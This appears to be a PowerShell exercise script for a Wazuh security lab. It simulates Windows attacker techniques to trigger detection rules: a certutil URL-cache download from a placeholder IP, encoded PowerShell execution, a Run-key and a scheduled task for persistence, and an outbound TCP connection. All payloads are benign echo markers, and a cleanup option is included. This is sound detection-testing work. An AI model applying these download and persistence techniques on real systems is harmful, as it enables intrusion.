param(
  [switch]$Cleanup
)

$ErrorActionPreference = "Stop"
$tempDrop = Join-Path $env:TEMP "ent_drop.ps1"
$iocPayload = Join-Path $env:TEMP "ent_ioc_payload.ps1"
$probeBin = Join-Path $env:TEMP "ent_probe.bin"
$regPath = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$regName = "WazuhEntLabTest"
$taskName = "WazuhEntLabTask"

if ($Cleanup) {
  Remove-Item -Path $tempDrop, $iocPayload, $probeBin -Force -ErrorAction SilentlyContinue
  if (Get-ItemProperty -Path $regPath -Name $regName -ErrorAction SilentlyContinue) {
    Remove-ItemProperty -Path $regPath -Name $regName
  }
  schtasks.exe /delete /tn $taskName /f 2>$null | Out-Null
  Write-Host "Cleaned up enterprise Windows test artifacts."
  exit 0
}

if ($env:WAZUH_ENT_AUTHORIZED -ne "I_OWN_THIS_LAB") {
  throw "Set `$env:WAZUH_ENT_AUTHORIZED = 'I_OWN_THIS_LAB' before running these exercises."
}

Write-Host "[1/5] Dropping benign Temp script and CDB IOC payload (rules 100404, 100426)..."
Set-Content -Path $tempDrop -Value "# Benign enterprise-soc-lab Windows Temp drop marker" -Encoding UTF8
# Exact LF payload matching wazuh/lists/ioc-hashes SHA-256:
# e647268df95e4f8f230f205f5f154d6645663a8215f17920858a91a77337744b
$utf8NoBom = New-Object System.Text.UTF8Encoding($false)
[System.IO.File]::WriteAllText($iocPayload, "# Wazuh enterprise lab benign IOC test payload`n", $utf8NoBom)

Write-Host "[2/5] Simulating encoded PowerShell + LOLBin URL probe (rules 100421, 100422)..."
$cmd = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes("Write-Output 'Wazuh Enterprise Lab Windows Test'"))
powershell.exe -NoProfile -EncodedCommand $cmd | Out-Null
try {
  $p = Start-Process -FilePath "certutil.exe" -ArgumentList @("-urlcache", "-split", "-f", "http://198.51.100.42/nonexistent.bin", $probeBin) -NoNewWindow -PassThru -ErrorAction SilentlyContinue
  if ($p) {
    $null = $p.WaitForExit(3000)
    if (-not $p.HasExited) { $p.Kill() }
  }
} catch {}

Write-Host "[3/5] Adding Run-key and scheduled task markers (rules 100423, 100424)..."
New-ItemProperty -Path $regPath -Name $regName -Value "cmd.exe /c echo ok" -PropertyType String -Force | Out-Null
schtasks.exe /create /tn $taskName /tr "cmd.exe /c echo wazuh_ent_lab_ok" /sc ONCE /st 23:59 /f | Out-Null

Write-Host "[4/5] Simulating Sysmon NetworkConnect to CDB IOC IP 198.51.100.42 (rule 100425)..."
try {
  $client = New-Object System.Net.Sockets.TcpClient
  $iar = $client.BeginConnect("198.51.100.42", 80, $null, $null)
  $null = $iar.AsyncWaitHandle.WaitOne(2000)
  $client.Close()
} catch {}

Write-Host "[5/5] Done. Inspect Dashboard and mTLS SOAR webhooks for rules 100404, 100421-100426."
Write-Host "Clean up with: .\endpoints\windows\run-enterprise-exercises.ps1 -Cleanup"
